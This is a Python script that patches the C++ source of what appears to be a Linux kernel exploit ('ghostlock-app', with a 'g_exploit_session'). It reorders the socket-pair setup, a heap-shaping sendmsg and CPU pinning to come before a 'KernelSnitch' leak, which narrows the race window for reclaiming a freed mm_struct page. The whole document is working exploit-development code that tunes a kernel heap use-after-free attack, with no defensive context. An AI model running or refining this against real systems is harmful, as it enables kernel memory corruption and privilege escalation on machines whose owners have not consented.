"""Hoist the socket pair, the shaping send and the core pinning ahead of the
KernelSnitch leak (GLK_SEND_EARLY), so the only work left between the leak
child's exit and the reclaim send is the in-memory page build."""
import io
import re

P = r"ghostlock-app\src\core\support\util.cpp"
src = io.open(P, encoding="utf-8").read()

ANCHOR = """        session::g_exploit_session.heap.skb_buffer = std::make_unique<unsigned char[]>(kernel::SKB_SEND_SIZE);
        memset(skb_buf(), 0x41, kernel::SKB_SEND_SIZE);
"""
assert ANCHOR in src, "memset anchor missing"

EARLY = ANCHOR + """
        /* GLK_SEND_EARLY: the leaked mm_struct block must still be free when the
         * reclaim send hands the page to the socket.  Building the sockets and
         * paying for the 64 KiB shaping send *before* the leak removes every
         * allocation from the critical window; afterwards only the in-memory page
         * build and the frees remain. */
        const bool send_early = std::getenv("GLK_SEND_EARLY") != nullptr;
        std::array<int32_t, 2> pcp_shaping_sv{};
        struct iovec iov{};
        struct msghdr msg{};
        if (send_early) {
            SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
            session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
            int32_t early_sndbuf = 1 << 20;
            setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &early_sndbuf, sizeof(early_sndbuf));
            int32_t early_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
            if (early_flags >= 0) {
                fcntl(reclaim_sv[0], F_SETFL, early_flags | O_NONBLOCK);
            }
            SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));
            iov.iov_base = skb_buf();
            iov.iov_len = kernel::SKB_SEND_SIZE;
            msg.msg_iov = &iov;
            msg.msg_iovlen = 1;
            SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));
            kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            sched_yield();
            sched_yield();
            sched_yield();
            sched_yield();
        }
"""
src = src.replace(ANCHOR, EARLY, 1)

ORIG = """        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
        session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
        int32_t sndbuf = 1 << 20;
        setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        int32_t reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
        if (reclaim_flags >= 0) {
            fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
        }
        std::array<int32_t, 2> pcp_shaping_sv{};
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));

        struct iovec iov{};
        iov.iov_base = skb_buf();
        iov.iov_len = kernel::SKB_SEND_SIZE;

        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
"""
assert ORIG in src, "original socket block missing"

LATE = """        if (!send_early) {
            SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
            session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
            int32_t sndbuf = 1 << 20;
            setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
            int32_t reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
            if (reclaim_flags >= 0) {
                fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
            }
            SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));
            iov.iov_base = skb_buf();
            iov.iov_len = kernel::SKB_SEND_SIZE;
            msg.msg_iov = &iov;
            msg.msg_iovlen = 1;
            SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));
            kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            sched_yield();
            sched_yield();
            sched_yield();
            sched_yield();
        }
"""
src = src.replace(ORIG, LATE, 1)

io.open(P, "w", encoding="utf-8", newline="\n").write(src)
print("patched", len(src))
